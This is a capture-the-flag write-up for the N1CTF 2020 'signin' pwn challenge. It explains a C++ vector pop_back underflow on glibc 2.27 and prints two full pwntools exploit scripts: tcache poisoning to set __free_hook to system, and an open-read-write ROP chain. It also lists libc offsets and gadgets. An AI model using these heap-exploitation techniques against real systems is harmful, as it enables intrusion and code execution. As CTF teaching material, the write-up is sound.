# N1CTF 2020 - Pwn - SignIn Writeup

## 题目信息 / Challenge Info
- **比赛 / CTF:** N1CTF 2020
- **类别 / Category:** pwn
- **题目 / Challenge:** signin
- **分值 / Score:** 500
- **协议 / Protocol:** tcp, port `13337` (`nc target 13337`)
- **附件 / Files:** `signin` (ELF x86-64, C++), `libc.so` (Ubuntu GLIBC **2.27**-3ubuntu1.2)
- **Flag 位置 / Flag location:** `/home/ctf/flag` (the binary's CWD is `/home/ctf`, so `./flag` works; also try `/flag`). The flag is read from disk by the exploit (no flag printed by the program itself).

## 二进制分析 / Binary Analysis

`signin` is a C++ menu program. `checksec`:

```
Arch:     amd64-64-little
RELRO:    Full RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      PIE enabled
```

Full protections + a heap allocator (glibc 2.27 with tcache, **no** tcache key, **no** safe-linking). The program keeps **two global `std::vector<unsigned long>`** (`p_1` at `.bss+0x...2a0`, `p_2` at `.bss+0x...2c0`). The menu (decompiled):

```cpp
void main() {
    setbuf(stdin,0); setbuf(stdout,0); setbuf(stderr,0);
    while (true) {
        show_menu();               // 1.new / 2.delete / 3.show / 4.exit
        cin >> choice;
        switch (choice) {
            case 1: add();   break;   // push_back
            case 2: del();   break;   // pop_back  <-- vulnerable
            case 3: show();  break;   // print back()
            case 4: exit(0);
        }
    }
}
```

```cpp
// add: push_back a size_t into vector 1 or 2
void add() {
    cout << "Index:";  cin >> idx;     // 1 or 2 -> which vector
    cout << "Number:"; cin >> num;     // unsigned long
    if (idx == 1) p_1.push_back(num);
    if (idx == 2) p_2.push_back(num);
}

// show: print the LAST element (back() == *(end()-1)) of vector 1 or 2
void show() {
    cout << "Index:"; cin >> idx;
    if (idx == 1) cout << p_1.back();   // *(end - 8)
    if (idx == 2) cout << p_2.back();
}

// del: pop_back WITHOUT checking whether the vector is empty
void del() {
    cout << "Index:"; cin >> idx;
    if (idx == 1) p_1.pop_back();
    if (idx == 2) p_2.pop_back();
}
void pop_back() {                       // sub_1364
    this->end -= 8;                     // <- no empty check!
    _Destroy(this->end);                // for size_t this is a no-op
}
```

## 漏洞 / Vulnerability

`del` (choice 2) is `pop_back` with **no empty check**. Because the element type is `unsigned long` (trivially destructible), `pop_back` only does:

```
end -= 8;          // decrement the end pointer, nothing else
```

So calling `del` on an **empty** vector makes `end` go **below** `begin` (underflow). After the underflow:

- `show` reads `*(end - 8)` → **out-of-bounds read** of heap memory below the data buffer (leak).
- `add` (`push_back`) checks `end == cap_end`; since `end < begin <= cap_end`, it is `false`, so it writes the new number at `*end` and advances `end += 8` → **out-of-bounds write** of heap memory below the data buffer.

By repeatedly `del`-ing an empty vector we can walk `end` backwards across the heap: read freed-chunk metadata (libc / heap leaks), then reach the **tcache_perthread_struct** or a **freed chunk's `fd`** to poison a tcache bin and gain an arbitrary allocation.

## 解题思路 / Strategy (libc 2.27)

The heap layout is deterministic for this binary+libc. Filling `p_1` with ~257 elements forces a series of `vector` reallocations (`cap` 1→2→4→…→256→512). Each realloc `malloc(new)`, `memcpy`, `free(old)`. The freed old buffers (chunk sizes 0x20, 0x30, 0x40, 0x50, 0x90, 0x110, 0x210, 0x410) go to tcache bins, and the cap-256 buffer (a **0x810** chunk) is freed into the **unsorted bin**. The current buffer is the cap-512 (`0x1010`) chunk.

Heap layout (offsets relative to `heap_base`), after 257 `add(1, ...)`:

```
0x0000  tcache_perthread_struct   (chunk 0x250:  counts[64] @ +0x10, entries[64] @ +0x50)
0x0250  0x20 chunk  (freed -> tcache bin0)   user @ 0x0260
0x0270  0x30 chunk  (freed -> tcache bin1)   user @ 0x0280
0x02a0  0x40 chunk  (freed -> tcache bin2)   user @ 0x02b0
0x02e0  0x50 chunk  (freed -> tcache bin3)
0x0330  0x90 chunk  (freed -> tcache bin7)
0x03c0  0x110 chunk (freed -> tcache bin15)
0x04d0  0x210 chunk (freed -> tcache bin33)
0x06e0  0x410 chunk (freed -> tcache bin63)
0x0af0  0x810 chunk (freed -> UNSORTED BIN)  user @ 0x0b00  (fd = &main_arena+0x60)
0x1300  0x1010 chunk (CURRENT p_1 buffer)    begin1 = 0x1310
0x2310  top chunk
```

1. **Leak libc.** `del(1)` until `end1` walks back into the freed 0x810 unsorted chunk. `show(1)` reads its `fd` = unsorted-bin head = `main_arena + 0x60`.
   - `libc_base = leak - 0x3ebca0`   (verified: `__malloc_hook+0x10 = main_arena = 0x3ebc40`; `+0x60 = 0x3ebca0`).
2. **Reach a tcache control point.** Keep `del(1)`-ing so `end1` walks further back to a tcache `fd` slot (or into the `tcache_perthread_struct` `entries[]`).
3. **Poison a tcache bin.** `add(1, ptr)` writes `ptr` into that slot, redirecting the next allocation of that size to an arbitrary address.
4. **Hijack `__free_hook`.** Point a poisoned tcache bin at `__free_hook - 8` (or directly at `__free_hook`). Then allocations from `p_2` (which is still empty, so its first `push_back`s trigger `malloc`) follow the poisoned chain and let us write:
   - `"/bin/sh\x00"` and `system` so that `__free_hook = system`, plus a chunk holding `"/bin/sh"`.
5. **Trigger.** `free` a chunk whose data begins with `"/bin/sh"` → calls `system("/bin/sh")` → shell → `cat /flag` (or `cat ./flag`).

> If `execve`/`system`/one-gadget are unusable on the actual remote (some players reported this), fall back to **ORW** (open/read/write) ROP: leak the stack via `__environ`, poison a tcache bin pointing at a stack return address, write an `open("/flag")+read+puts` ROP chain through `p_2` allocations, and trigger it. See the fallback exploit below.

## 已验证的 libc 2.27 偏移 / Verified offsets (from the provided `libc.so`)

```
main_arena                = 0x3ebc40   (= __malloc_hook + 0x10)
unsorted-bin head (leak)  = 0x3ebca0   (main_arena + 0x60)   <-- libc leak subtract this
__free_hook              = 0x3ed8e8
__malloc_hook            = 0x3ebc30
__realloc_hook           = 0x3ebc28
system                   = 0x4f4e0
__environ / environ      = 0x3ee098
open                     = 0x10fd50
read                     = 0x110180
puts                     = 0x80a30
"/bin/sh"                = 0x1b40fa
```

ROP gadgets (verified present in this libc):
```
pop rdi ; ret            = 0x2155f
pop rsi ; ret            = 0x23e8a
pop rdx ; ret            = 0x1b96
pop rdx ; pop rsi ; ret  = 0x130889
```

one-gadget candidates (for reference; may fail due to constraints, hence ORW fallback):
```
0x4f3d5   constraints: rcx == NULL
0x4f432   constraints: [rsp+0x40] == NULL
0x10a41c  constraints: [rsp+0x70] == NULL
```

## 运行环境 / Running the exploit

The binary must run against the **provided libc 2.27** (the intended libc). Patch it locally so it uses the 2.27 loader/libc:

```bash
# extract the matching 2.27 loader (ld-2.27) from the ubuntu 18.04 libc package, then:
patchelf --set-interpreter ./ld-2.27.so --set-rpath . --replace-needed libc.so.6 libc.so signin
# or run without patching using LD_PRELOAD with a 2.27 loader:
#   ./ld-2.27.so --library-path . ./signin
```

For the challenge target use `remote('target', 13337)`. The flag is at `/home/ctf/flag` (`./flag` from the binary's CWD); also try `/flag`.

## 参考解法 A — `__free_hook` = `system` (官方 / official, libc 2.27)

From the official Nu1L writeup (cleaned up). The `257 / 514 / 269` counts are tuned to the deterministic heap layout; verify with `gdb`/`heap` locally which tcache slot `end1` lands on (poison target = a tcache `fd` whose size `p_2` will allocate).

```python
#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
#context.log_level = 'debug'

libc = ELF('./libc.so')            # the provided 2.27 libc
# s = process('./signin')          # local (patchelf'd to libc 2.27)
s = remote('target', 13337)        # challenge target

def add(idx, num):
    s.sendlineafter(b'>>', b'1')
    s.sendlineafter(b'Index:', str(idx).encode())
    s.sendlineafter(b'Number:', str(num).encode())

def free(idx):
    s.sendlineafter(b'>>', b'2')
    s.sendlineafter(b'Index:', str(idx).encode())

def show(idx):
    s.sendlineafter(b'>>', b'3')
    s.sendlineafter(b'Index:', str(idx).encode())

# 1) fill p_1 -> triggers vector reallocations; cap-256 buffer (0x810 chunk)
#    ends up freed into the unsorted bin.
for i in range(257):
    add(1, 1)

# 2) pop_back far past empty -> end1 walks back into the freed 0x810 chunk.
#    show reads its fd == unsorted-bin head == main_arena + 0x60.
for i in range(514):
    free(1)
show(1)
leak = int(s.recvline(keepends=False))
libc_base = leak - 0x3ebca0
success('libc_base = %#x', libc_base)

free_hook = libc_base + libc.sym['__free_hook']     # 0x3ed8e8
system   = libc_base + libc.sym['system']           # 0x4f4e0

# 3) walk end1 further back to a tcache fd slot / tcache struct entry.
for i in range(269):
    free(1)
show(1)                       # (debug: this leak is a heap address)

# 4) poison a tcache bin so the next allocation(s) of that size go to free_hook-8.
add(1, free_hook - 0x8)

# 5) p_2 allocations follow the poisoned chain:
#    write "/bin/sh\x00" and then `system` so __free_hook = system
#    and a chunk holds "/bin/sh".
add(2, u64(b'/bin/sh\x00'))
add(2, system)

# 6) trigger free("/bin/sh") -> system("/bin/sh")
s.sendlineafter(b'>>', b'2')
s.sendlineafter(b'Index:', b'2')

s.interactive()
# then:  cat /flag   (or  cat ./flag / cat /home/ctf/flag)
```

Expected: a shell. The flag looks like `n1ctf{***REDACTED***}` (redacted here).

## 参考解法 B — ORW ROP (robust fallback when execve is blocked)

If `system`/one-gadget do not yield a shell on the remote, use open–read–write. This variant (from `i0gan`'s writeup, gadgets verified against the provided libc) leaks the stack via `__environ`, poisons a tcache bin to point at a saved return address on the stack, and writes a short ROP chain through `p_2` allocations. A `push_back` that grows `p_2` past `0x80` bytes lands the chain on the stack and triggers the ROP.

```python
#!/usr/bin/env python3
from pwn import *
context.arch = 'amd64'

libc = ELF('./libc.so')
# io = process('./signin')
io = remote('target', 13337)

def ad(i, n):
    io.sendlineafter(b'>>', b'1'); io.sendlineafter(b'Index:', str(i).encode()); io.sendlineafter(b'Number:', str(n).encode())
def rm(i):
    io.sendlineafter(b'>>', b'2'); io.sendlineafter(b'Index:', str(i).encode())
def dp(i):
    io.sendlineafter(b'>>', b'3'); io.sendlineafter(b'Index:', str(i).encode())

# --- leak libc (same idea as solution A) ---
for i in range(258): ad(1, i)
for i in range(258): rm(1)
for _ in range((0xef0 - 0x6e0) // 8 - 1): rm(1)
dp(1); leak = int(io.recvline())
libc_base = leak - 0x3ebca0
success('libc_base = %#x', libc_base)

# --- leak heap (walk further back, read a heap pointer) ---
t = 0x20 + 0x30 + 0x50 + 0x90 + 0x110 + 0x210 + 0x410
for _ in range(t // 8): rm(1)
dp(1); leak = int(io.recvline())
heap_base = leak - <HEAP_OFFSET>          # determine locally (e.g. leak - (chunk user addr - heap_base))
success('heap_base = %#x', heap_base)

# --- walk end1 back into the tcache_perthread_struct, poison entries ---
t = 72721 + 593                            # tuned; confirm with gdb
for _ in range(t // 8 - 4): rm(1)
environ = libc_base + libc.sym['environ']   # 0x3ee098

# poison a tcache entry so p_2's allocation returns &environ -> leak stack
ad(1, environ + 8)
ad(2, 0); ad(2, 0); ad(2, 0)
rm(2); rm(2); rm(2)
dp(2); stack = int(io.recvline())
success('stack = %#x', stack)
stack_ret = stack - <ENV_TO_RET_OFFSET>     # distance from environ value to add()'s saved ret; find locally

# fix the chunk size we corrupted so free() doesn't abort
rm(2); rm(2); ad(2, 0x31); ad(2, 0x31)

# poison tcache entries so an 0x90-bin allocation returns &stack_ret (ROP target)
ad(1, 0)
p_a = heap_base + <0x41_BIN_CHUNK_OFFSET>; ad(1, p_a)
for _ in range(3): ad(1, 0)
p_a = heap_base + <0x71_BIN_CHUNK_OFFSET>; ad(1, p_a)
for _ in range(6): ad(1, 0)
flag_addr = heap_base + 0xc0
ad(1, u64(b'./flag\x00\x00'))             # "./flag" string stored on the heap
ad(1, stack_ret)

# --- build ORW ROP via p_2 push_backs that land on the stack ---
libc_read  = libc_base + libc.sym['read']
libc_open  = libc_base + libc.sym['open']
libc_puts  = libc_base + libc.sym['puts']
pop_rdi     = libc_base + 0x2155f
pop_rsi     = libc_base + 0x23e8a
pop_rdx     = libc_base + 0x1b96
pop_rdx_rsi = libc_base + 0x130889

# open("./flag", 0)
ad(2, pop_rdi); ad(2, flag_addr)
ad(2, pop_rdx_rsi); ad(2, 0); ad(2, 0)
ad(2, libc_open)
# read(3, flag_addr+0x100, 0x100)
ad(2, pop_rdi); ad(2, 3)
ad(2, pop_rsi); ad(2, flag_addr + 0x100)
ad(2, pop_rdx); ad(2, 0x100)
ad(2, libc_read)
# puts(flag_addr+0x100)
ad(2, pop_rdi); ad(2, flag_addr + 0x100)
ad(2, libc_puts)
# trigger: a push_back that grows p_2 > 0x80 spills the chain onto the stack return slot
ad(2, 0)

io.interactive()
```

Notes on the ORW variant:
- `<HEAP_OFFSET>`, `<ENV_TO_RET_OFFSET>`, `<0x41_BIN_CHUNK_OFFSET>`, `<0x71_BIN_CHUNK_OFFSET>` and the `t = ...` walk counts are **heap-layout dependent**; determine them with `gdb` + `heap`/`vis_heap_chunks` on a local run (the layout is deterministic, so the offsets are fixed once found).
- The ROP must be short enough to fit before the spill that triggers it (hence open/read/puts, no execve).
- Flag string is `./flag` (resolves to `/home/ctf/flag`); use `/flag` if that is where the remote stores it.

## 调试要点 / Debugging tips
- Run locally against libc 2.27 (patchelf or `./ld-2.27.so --library-path . ./signin`).
- `b *_start`, `heap`, `vis_heap_chunks`, `bins`, `p/tcache` to confirm where `end1` lands after the underflow and which tcache bin you poisoned.
- The two key invariants: (1) `show(1)` after the first walk prints a **libc** value (`leak - 0x3ebca0 == libc_base`); (2) after poisoning, the very next allocation of the poisoned size returns your chosen address.
- Remote may be slow (the description warns about this) — test locally first, then send.

## Flag
The flag format is `n1ctf{***REDACTED***}`. (Actual flag value redacted.)